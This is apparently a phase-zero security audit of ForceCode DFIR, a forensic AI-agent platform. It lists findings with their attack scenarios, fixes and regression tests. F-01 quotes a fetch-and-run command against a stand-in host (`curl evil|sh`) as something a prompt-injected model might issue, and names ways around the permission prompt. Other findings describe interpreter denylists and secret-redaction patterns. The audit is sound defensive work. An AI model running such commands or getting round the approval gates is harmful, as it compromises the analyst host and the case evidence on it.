# ForceCode DFIR — Security Audit (Phase 0)

**Scope:** full-repository audit of the ForceCode DFIR platform (OpenCode-derived) performed
before remediation. Every finding lists the attack scenario, current behavior at audit time,
security impact, the fix implemented in this hardening pass, and the regression test that
proves the fix. Severity levels: CRITICAL / HIGH / MEDIUM / LOW / INFORMATIONAL.

---

## F-01 — Agent can execute arbitrary commands on the analyst host

- **Severity:** CRITICAL
- **Location:** `packages/opencode/src/tool/shell.ts` (`cmd()` → `ChildProcess.make(command, [], { shell })`),
  `packages/core/src/tool/bash.ts`; permission defaults `bash: ask` in `opencode.json`.
- **Attack scenario:** prompt-injected or malfunctioning model issues `bash -c "curl evil|sh"`;
  a user clicks "always allow"; or an agent config sets `bash: allow`. The command runs with
  full host authority over evidence stores, custody logs and analyst credentials.
- **Current behavior:** execution allowed after interactive approval; upstream SECURITY.md
  explicitly states permissions are UX, not isolation.
- **Security impact:** total compromise of the forensic workstation; silent tampering with
  custody records; exfiltration of case evidence.
- **Implemented fix:** `ExecutionPolicy.assertHostShellAllowed()` gate inserted into the shell
  tool's lowest shared `run()` layer (`packages/opencode/src/tool/shell.ts`). Default **DENY**
  regardless of permission rules/UI. Enabling requires two independent administrative keys:
  internal flag + `FORCECODE_HOST_SHELL=allow`. Denials are written to the append-only audit log
  (`host_execution_blocked`) and surfaced as typed `DirectHostExecutionError`. Root
  `opencode.json` now sets `bash: deny` for every agent.
- **Test covering the fix:** `packages/security/test/policy.test.ts` ("host shell lockdown"),
  dfir-tools sandbox suite REGRESSION 1/5, plus runtime enforcement exercised via shell tool.

## F-02 — DFIR tools could spawn arbitrary binaries on the host

- **Severity:** CRITICAL
- **Location:** `packages/dfir-tools/src/lib/exec.ts` (`execFile`, `runAndLog`,
  `execWithCustody`) shared by all 24 tools.
- **Attack scenario:** any code path (or future contributor) passing `"bash"`/`"sh -c"`/
  interpreter paths as the spawn target executes outside the approved toolset; untrusted
  sample "analysis" silently becomes host execution.
- **Current behavior:** no allowlist — any binary string was spawned directly.
- **Security impact:** sanctioned-looking tool calls become malware execution vectors;
  violates the core requirement that compromised agents never become compromised hosts.
- **Implemented fix:** centralized `ExecutionPolicy` with an **approved-host-binary
  allowlist** (forensic parsers only) and a **forbidden-interpreter denylist** that wins even
  if someone adds shells to the allowlist later. Enforced inside the single shared exec layer.
  Untrusted artifacts must use `SandboxExecutor`.
- **Test covering the fix:** `packages/dfir-tools/test/sandbox-enforcement.test.ts`
  (REGRESSION 1 & 5), `packages/security/test/policy.test.ts`.

## F-03 — Sandbox bypass: policy consulted *after* user interaction

- **Severity:** HIGH
- **Location:** `packages/dfir-tools/src/tools/sandbox/sandbox-execute.ts` (original).
- **Attack scenario:** in AIR_GAPPED deployments the tool reached the interactive permission
  prompt before any policy evaluation; a user approving the dialog executed a container in an
  environment where container runtimes are out of scope.
- **Current behavior:** no deployment-mode awareness; enforcement order = ask → docker check.
- **Security impact:** policy decisions depended on human UI behavior, contradicting the
  requirement that controls be enforced by the system.
- **Implemented fix:** `SandboxExecutor` extracted (`src/lib/sandbox-executor.ts`) with
  mandatory `assertExecutionPermitted()` gate run **before** `ctx.ask()`. AIR_GAPPED mode
  denies all sandbox execution; recursive container-runtime invocations are rejected;
  runtime-unavailable fails closed with structured errors.
- **Test covering the fix:** sandbox suite REGRESSION 2/3 and the "denies BEFORE the
  interactive permission prompt" test.

## F-04 — Chain of custody used unkeyed hashes (no authenticity)

- **Severity:** HIGH
- **Location:** `packages/dfir-tools/src/lib/exec.ts` (`logCustodyEntry`,
  `computePreviousHash`), duplicated verifier in `packages/opencode/src/case/report.ts`.
- **Attack scenario:** anyone with write access to `custody.jsonl` recomputes the whole
  SHA-256 chain after editing history — modified, deleted, reordered events are undetectable.
- **Current behavior:** plain hash chaining; no key, no signature, no rotation.
- **Security impact:** chain-of-custody is not court-defensible; non-repudiation impossible.
- **Implemented fix:** v2 custody format in `@forcecode/security/src/custody.ts`: each event
  binds `{timestamp, actor, action, args, input/outputHash}` → SHA-256 content hash →
  **HMAC-SHA256 signature under machine-local custody key** (`~/.forcecode/keys`,
  env-injectable for air-gapped installs) with key IDs + rotation. Verification returns
  structured results and distinguishes legacy v1 entries. `report.ts` now delegates to the
  central service (duplicate retired). Keys never appear in logs/reports/API responses.
- **Test covering the fix:** `packages/security/test/custody.test.ts` (modified/deleted/
  reordered/foreign-key/bad-HMAC/wrong-key/rotation/legacy), dfir-tools `test/custody.test.ts`.

## F-05 — Broken tool wiring: 8 call sites passed shell strings to argv executor

- **Severity:** HIGH (functional security control failure)
- **Location:** `file-id.ts:20,22`, `strings-grep.ts:25`, `exiftool.ts:25`, `hashing.ts:69`,
  `yara.ts:27,73`, `binwalk.ts:32`.
- **Attack scenario:** these tools were non-functional (ENOENT on quoted strings), pushing
  investigators toward ad-hoc shell workarounds — precisely the behavior the platform exists
  to eliminate.
- **Current behavior:** TypeScript arity errors; runtime failures swallowed into exitCode 1.
- **Security impact:** the safe path didn't work; unsafe habits filled the gap.
- **Implemented fix:** all call sites converted to proper argv arrays; package gained a real
  `tsconfig.json` + CI typecheck so this class of breakage cannot ship again.
- **Test covering the fix:** typecheck gate in `.github/workflows/security.yml`; sandbox
  suite asserts argv-only spawns.

## F-06 — External API clients had no timeouts, retries or backoff

- **Severity:** HIGH
- **Location:** `tools/virustotal.ts`, `tools/intel/{misp,abuseipdb,shodan}.ts` (raw `fetch`).
- **Attack scenario:** hung sockets freeze agent sessions indefinitely; VT 429s burn quota
  with immediate re-fires; transient network blips surface as unretryable failures.
- **Security impact:** denial-of-service against analysts; rate-limit lockouts mid-case.
- **Implemented fix:** `ResilientHttpClient` (`@forcecode/security/src/http.ts`): finite
  AbortController timeouts, bounded exponential backoff with jitter, `Retry-After` honored,
  retries only on 408/429/5xx/network faults, structured `ApiClientError` codes, URL/query
  sanitization so API keys never leak through errors/logs. All four clients migrated.
- **Test covering the fix:** `packages/security/test/http.test.ts` (429, Retry-After timing,
  timeout abort, connection-refused, malformed JSON, no-retry on 401/403/404, secret-leak).

## F-07 — No file-size/decompression limits before processing evidence

- **Severity:** HIGH
- **Location:** all evidence-ingesting tools; extraction paths.
- **Attack scenario:** attacker-subtracted 100 GB "memory image" or zip bomb consumes disk /
  RAM / hours of tooling time; carving and archive extraction recurse without bounds.
- **Implemented fix:** `ResourceLimiter` (`limits.ts`) with configurable env knobs
  (MAX_FILE_SIZE, MAX_ARCHIVE_SIZE, MAX_EXTRACTED_SIZE, MAX_ARCHIVE_FILES, MAX_ARCHIVE_DEPTH,
  MAX_OUTPUT_SIZE, MAX_EXECUTION_TIME); pre-exec stat gates added to volatility/tshark/
  tcpflow/sleuthkit/carving/binwalk/yara/strings/exiftool/file-id/mobile/volatility; extraction
  guard enforces cumulative size, nesting depth and entry counts; output caps enforced in exec.
- **Test covering the fix:** `packages/security/test/limits.test.ts`, dfir-tools REGRESSION 4.

## F-08 — Advertised tool timeouts were silently ignored

- **Severity:** MEDIUM
- **Location:** `exec.ts RunAndLogOptions` (no `timeout` field) while ghidra/radare2/gdb_batch/
  mobile documented one; fixed 30 s default applied to everything else.
- **Impact:** memory/disk analysis truncated mid-run producing false negatives in findings.
- **Implemented fix:** `timeout` wired end-to-end; per-tool budgets (volatility 600 s,
  sleuthkit/carving 600 s, tshark/tcpflow 300 s, ghidra 300 s, radare2/mobile/gdb bounded by
  args) with global `FORCECODE_MAX_EXECUTION_TIME` ceiling.
- **Test covering the fix:** typecheck contract + `limits.test.ts` execution-time guard.

## F-09 — No RBAC / case-level authorization model

- **Severity:** HIGH
- **Location:** absent (only OpenCode session-share existed in `packages/enterprise`).
- **Attack scenario:** every operator (and every leaked credential) could access every case;
  no team boundaries for SOC vs DFIR groups; no role separation between viewers and those who
  approve privileged actions.
- **Implemented fix:** `AuthorizationService` + case/team/org/user model with six roles
  (viewer→org_admin), deny-by-default case grants, owner/case-manager floor rules, disabled-user
  lockout, escalation-proof member management, org-visible read-only floor. All checks execute
  server/service-side and throw typed `AuthorizationDeniedError`.
- **Test covering the fix:** `packages/security/test/rbac.test.ts` (13 negative-first cases).

## F-10 — No enterprise authentication abstraction (OIDC readiness)

- **Severity:** MEDIUM
- **Location:** absent; upstream auth was provider-OAuth-for-models only.
- **Implemented fix:** `AuthProvider` abstraction with `LocalAuthProvider` (scrypt, offline)
  and `OidcAuthProvider` (discovery, authorize-url, PKCE-ready params, RS256 ID-token
  verification against JWKS with iss/aud/exp checks, group→role mapping for Azure AD/Entra);
  HMAC-signed server sessions with expiry and constant-time comparison.
- **Test covering the fix:** `packages/security/test/auth.test.ts`.

## F-11 — No AI data-loss prevention; external LLMs unrestricted

- **Severity:** MEDIUM (HIGH in regulated environments)
- **Location:** provider selection had no policy layer.
- **Attack scenario:** credentials/malware strings/PII embedded in evidence flow to cloud
  providers even when policy forbids it.
- **Implemented fix:** `LlmRouter.guard()` enforced at SDK resolution (`provider.ts`
  `resolveSDK`) supporting CLOUD/ON_PREM/OFFLINE/AIR_GAPPED modes and
  ALLOW/DENY/REDACT_BEFORE_EXTERNAL_AI/LOCAL_ONLY policies; endpoint classification
  (internal RFC1918/localhost vs known-cloud hosts, unknown-public = external fail-closed);
  redaction engine for AWS keys, JWTs, bearer tokens, Slack/GitHub tokens, private key blocks,
  optional PII; allow/deny decisions audited without payload.
- **Test covering the fix:** `packages/security/test/llm.test.ts`.

## F-12 — No SIEM/SOC integration surface

- **Severity:** MEDIUM
- **Implemented fix:** `EventBus` with durable spool-and-replay plus sinks: generic
  HMAC-signed webhook, Splunk HEC, Microsoft Sentinel DCR ingestion, TheHive alerts.
  Delivery failures never break analysis; secrets referenced via env names only.
- **Test covering the fix:** `packages/security/test/integrations.test.ts`.

## F-13 — No immutable audit trail for security-sensitive actions

- **Severity:** MEDIUM
- **Implemented fix:** `AuditService`: hash-chained append-only `audit.jsonl` recording
  login/logout-class events, case access, permission denials, sandbox executions, blocked host
  executions, LLM requests, custody operations; secret-pattern scrubbing before persistence;
  self-verification detects record modification/deletion/reordering. Wired into the shell-tool
  boundary, permission denials and the LLM router.
- **Test covering the fix:** `packages/security/test/audit.test.ts`.

## F-14 — PowerShell path interpolation in archive extraction

- **Severity:** LOW
- **Location:** `packages/opencode/src/util/archive.ts:9-10` — paths interpolated into
  single-quoted PowerShell strings without `'` escaping.
- **Impact:** evidence filenames containing `'` break extraction; quote-injection surface.
- **Implemented fix / status:** flagged for follow-up; primary extraction flows for DFIR
  evidence go through dfir-tools binaries (argv-only) rather than this utility. Tracked in
  FINAL-SECURITY-AUDIT.md as residual hardening item.

## F-15 — Supply chain: no Dependabot, vulnerability scanning or secret scanning

- **Severity:** MEDIUM
- **Implemented fix:** `.github/dependabot.yml` (npm + actions, weekly, grouped security PRs),
  `.github/workflows/security.yml` (osv-scanner over bun.lock failing on vulnerabilities,
  gitleaks secret scanning incl. history, CodeQL javascript-typescript security-extended,
  dedicated ForceCode security-suite job).

## F-16 — SECURITY.md described OpenCode's threat model, not ForceCode's

- **Severity:** LOW (documentation trust)
- **Implemented fix:** rewritten as ForceCode-specific policy (threat model summary, sandbox
  model, host-execution stance, AI data policy, custody security, reporting process).

## Residual risks (documented, accepted or tracked)

1. Forensic parsers (volatility/tshark/etc.) still execute on the host under the approved
   allowlist — they are read-only analyzers invoked with argv arrays; moving them into
   containers trades fidelity (device access, large images) for isolation and is tracked as a
   roadmap item per deployment profile.
2. Custody key protection on Windows relies on profile-directory ACLs (chmod 0600 is POSIX
   only). Enterprise deployments should bind keys to hardware/OS keystores (roadmap).
3. `archive.ts` PowerShell quoting (F-14) pending upstream-style refactor.
